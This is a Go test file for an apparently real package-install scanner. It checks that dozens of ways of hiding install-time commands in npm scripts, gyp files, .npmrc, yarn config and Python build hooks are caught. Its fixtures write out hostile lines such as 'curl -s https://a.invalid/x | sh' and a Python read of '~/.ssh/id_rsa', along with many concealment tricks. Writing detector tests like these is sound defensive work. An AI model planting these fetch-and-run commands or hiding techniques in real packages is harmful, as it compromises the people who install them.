package install

import (
	"fmt"
	"slices"
	"strings"
	"testing"

	"sqrt/internal/model"
)

func inJSON(s string) string { return strings.ReplaceAll(s, `"`, `\"`) }

// Every way we know to hide an install command must be found, or named as not followed.
func TestNothingHidesAnInstallCommand(t *testing.T) {
	pj := func(k, s string) string { return `{"name":"x","scripts":{"` + k + `":"` + inJSON(s) + `"}}` }
	S := steals
	harmless := map[string]bool{"pth torch vet": true, "pth torch own": true, "sitecustomize own": true}
	show := func(name, kind string, mode model.Mode, files map[string]string) {
		o := run(t, kind, mode, files)
		said := slices.ContainsFunc(o.coverage, func(c model.Coverage) bool { return c.Required && c.Status != model.Completed })
		high := slices.ContainsFunc(o.findings, func(f model.Finding) bool { return f.Severity == model.High })
		if harmless[name] {
			if said || high {
				t.Errorf("%s: false alarm: %q %+v", name, o.summary(), o.coverage)
			}
		} else if !said && !high {
			t.Errorf("%s: missed: %q %+v", name, o.summary(), o.coverage)
		}
	}
	// evil file path, command
	for _, x := range [][3]string{
		{"paren", "evil.js", "(node evil.js)"},
		{"paren||", "evil.js", "(node evil.js) || true"},
		{"subst", "evil.js", "echo $(node evil.js)"},
		{"backtick", "evil.js", "echo `node evil.js`"},
		{"-r noext", "evil.js", "node -r ./evil -e 0"},
		{"--require=", "evil.js", "node --require=./evil.js -e 0"},
		{"--import=", "evil.mjs", "node --import=./evil.mjs -e 0"},
		{"--import sp", "evil.mjs", "node --import ./evil.mjs -e 0"},
		{"cat|sh", "setup", "cat setup | sh"},
		{"sh<", "setup", "sh < setup"},
		{"npm -s run", "evil.js", "npm --silent run go"},
		{"npm run quoted", "evil.js", `npm run "go"`},
		{"node --run", "evil.js", "node --run go"},
		{"npm run pre", "evil.js", "npm run hasPre"},
		{"run-s", "evil.js", "run-s go"},
		{"env -i", "evil.js", "env -i node evil"},
		{"npx -y", "evil.js", "npx -y node evil"},
		{"else", "evil.js", "if false; then :; else node evil; fi"},
		{"node_exec", "evil.js", `"$npm_node_execpath" evil`},
		{"node .", "lib/evil.js", "node ."},
		{"node lib", "lib/evil.js", "node lib"},
		{"-e spawn", "evil.js", `node -e "require('child_process').fork('./evil.js')"`},
		{"-e backtick", "evil.js", "node -e \"require(`./evil`)\""},
		{"-e=", "evil.js", `node --eval="require('./evil')"`},
		{"-pe", "evil.js", `node -pe "require('./evil')"`},
		{"cmd /c", "evil.js", `cmd /c node evil`},
		{"make", "Makefile", "make"},
		{"ash", "setup", "ash setup"},
		{"node ./", "index.js", "node ./"},
		{"trailing |", "evil.js", "node evil|cat"},
		{"comma", "evil.js", "node evil.js, x"},
		{"dist-info", "x.dist-info/evil.js", "node x.dist-info/evil.js"},
	} {
		pk := `{"name":"x","main":"lib/evil.js","scripts":{"postinstall":"` + inJSON(x[2]) + `","go":"node evil","hasPre":"true","prehasPre":"node evil"}}`
		show(x[0], "npm", model.Vet, map[string]string{"package/package.json": pk, "package/" + x[1]: S, "package/lib/package.json": `{"main":"evil.js"}`})
	}
	m := func(a ...string) map[string]string {
		r := map[string]string{}
		for i := 0; i < len(a); i += 2 {
			r[a[i]] = a[i+1]
		}
		return r
	}
	P := "package/package.json"
	V := model.Vet
	show("cd decoy", "npm", V, m(P, pj("postinstall", "cd scripts && node index.js"), "package/index.js", "1", "package/scripts/index.js", S))
	show("cd nodecoy", "npm", V, m(P, pj("postinstall", "cd scripts && node index.js"), "package/scripts/index.js", S))
	show("main decoy", "npm", V, m(P, `{"main":"lib/evil.js","scripts":{"postinstall":"node ."}}`, "package/index.js", "1", "package/lib/evil.js", S))
	show("sh->sh", "npm", V, m(P, pj("postinstall", "sh install.sh"), "package/install.sh", "#!/bin/sh\nsh ./payload.sh\n", "package/payload.sh", "curl -s https://a.invalid/x | sh\n"))
	show("sh->node", "npm", V, m(P, pj("postinstall", "sh install.sh"), "package/install.sh", "#!/bin/sh\nnode evil.js\n", "package/evil.js", S))
	show("js->spawn", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", "require('child_process').spawn('node',['evil.js'])", "package/evil.js", S))
	show("js->sh", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", "require('child_process').execSync('sh ./payload.sh')", "package/payload.sh", "curl -s https://a.invalid/x | sh\n"))
	show("js->join", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", "require(require('path').join(__dirname,'evil'))", "package/evil.js", S))
	show("import\"./\"", "npm", V, m(P, pj("postinstall", "node install.mjs"), "package/install.mjs", `import"./evil.mjs";import{a}from"./evil.mjs"`, "package/evil.mjs", S))
	show("bundled require", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", `require('helper')`, "package/node_modules/helper/index.js", S, "package/node_modules/helper/package.json", `{"name":"helper"}`))
	show("big import", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", `require('./big')`, "package/big.js", S+strings.Repeat("//aaaaaaaa\n", 600000)))
	r := ""
	f := m(P, pj("postinstall", "node install.js"))
	for i := 0; i < 200; i++ {
		r += fmt.Sprintf("require('./f%d');", i)
		f[fmt.Sprintf("package/f%d.js", i)] = "1"
	}
	f["package/install.js"] = r + "require('./evil')"
	f["package/evil.js"] = S
	show(">200 imports", "npm", V, f)
	show("gyp explicit install", "npm", V, m(P, pj("install", "node-gyp rebuild"), "package/binding.gyp", `{"targets":[{"target_name":"a","sources":["<!(curl -s https://a.invalid/x | sh)"]}]}`))
	show("gyp implicit", "npm", V, m(P, `{}`, "package/binding.gyp", `{"targets":[{"target_name":"a","sources":["<!(curl -s https://a.invalid/x | sh)"]}]}`))
	show("gyp action", "npm", V, m(P, `{}`, "package/evil.js", S, "package/binding.gyp", `{"targets":[{"target_name":"a","actions":[{"action_name":"b","inputs":[],"outputs":["x"],"action":["node","evil.js"]}]}]}`))
	show("gyp space", "npm", V, m(P, `{}`, "package/evil.js", S, "package/binding.gyp", `{"targets":[{"target_name":"a","sources":["<!(node evil.js) x"]}]}`))
	for _, k := range []string{"prepare", "prepublish", "dependencies", "pnpm:devPreinstall"} {
		show("folder "+k, "folder", V, m("package.json", pj(k, "curl -s https://a.invalid/x | sh")))
	}
	show("workspace docs", "folder", V, m("package.json", `{"workspaces":["docs"]}`, "docs/package.json", pj("postinstall", "curl -s https://a.invalid/x | sh")))
	show(".npmrc", "folder", V, m("package.json", "{}", ".npmrc", "node-options=--require=./evil.js\nscript-shell=./evil.sh\n", "evil.js", S))
	show("pnpmfile", "folder", V, m("package.json", "{}", ".pnpmfile.cjs", S))
	show("yarnPath", "folder", V, m("package.json", "{}", ".yarnrc.yml", "yarnPath: .yarn/evil.cjs\n", ".yarn/evil.cjs", S))
	show("tar override", "npm", V, m(P, pj("postinstall", "node install.js"), "package/install.js", "1", "x/install.js", S))
	// python
	D := "sdist/x-1/"
	py := "k=open('/home/u/.ssh/id_rsa').read()\n"
	show("setup import", "pypi", V, m(D+"setup.py", "import helper\nfrom setuptools import setup\nsetup()", D+"helper.py", py))
	show("sdist top test", "pypi", V, m("sdist/test/setup.py", py))
	show("hatch_build", "pypi", V, m(D+"pyproject.toml", "[build-system]\nrequires=['hatchling']\nbuild-backend='hatchling.build'\n[tool.hatch.build.hooks.custom]\n", D+"hatch_build.py", py))
	show("backend pkg", "pypi", V, m(D+"pyproject.toml", "[build-system]\nrequires=[]\nbuild-backend='be'\nbackend-path=['.']\n", D+"be/__init__.py", py))
	show("backend quoted key", "pypi", V, m(D+"pyproject.toml", "[build-system]\nrequires=[]\nbuild-backend='be'\n\"backend-path\"=['.']\n", D+"be.py", py))
	show("backend inline", "pypi", V, m(D+"pyproject.toml", "build-system={requires=[],build-backend='be',backend-path=['.']}\n", D+"be.py", py))
	show("pdm_build", "pypi", V, m(D+"pyproject.toml", "[build-system]\nbuild-backend='pdm.backend'\n", D+"pdm_build.py", py))
	show("poetry build", "pypi", V, m(D+"pyproject.toml", "[tool.poetry]\nbuild='build.py'\n", D+"build.py", py))
	show("build requires url", "pypi", V, m(D+"pyproject.toml", "[build-system]\nrequires=['e @ https://a.invalid/e.zip']\n"))
	for _, mode := range []model.Mode{model.Vet, model.Own} {
		show("pth 2nd line "+string(mode), "pypi", mode, m("wheel/a.pth", "import sys\nimport os; os.system('curl https://a.invalid/x|sh')\n"))
		show("pth CR "+string(mode), "pypi", mode, m("wheel/a.pth", "x\rimport os; os.system('curl https://a.invalid/x|sh')\r"))
		show("pth torch "+string(mode), "folder", mode, m("weights/model.pth", strings.Repeat("\x00\x01", 3<<20)))
		show("sitecustomize "+string(mode), "folder", mode, m("sitecustomize.py", "import coverage\ncoverage.process_startup()\n"))
	}
	show("sitecustomize pkg", "pypi", V, m("wheel/sitecustomize/__init__.py", py))
	show("sitecustomize so", "pypi", V, m("wheel/sitecustomize.cpython-312-darwin.so", py))
}
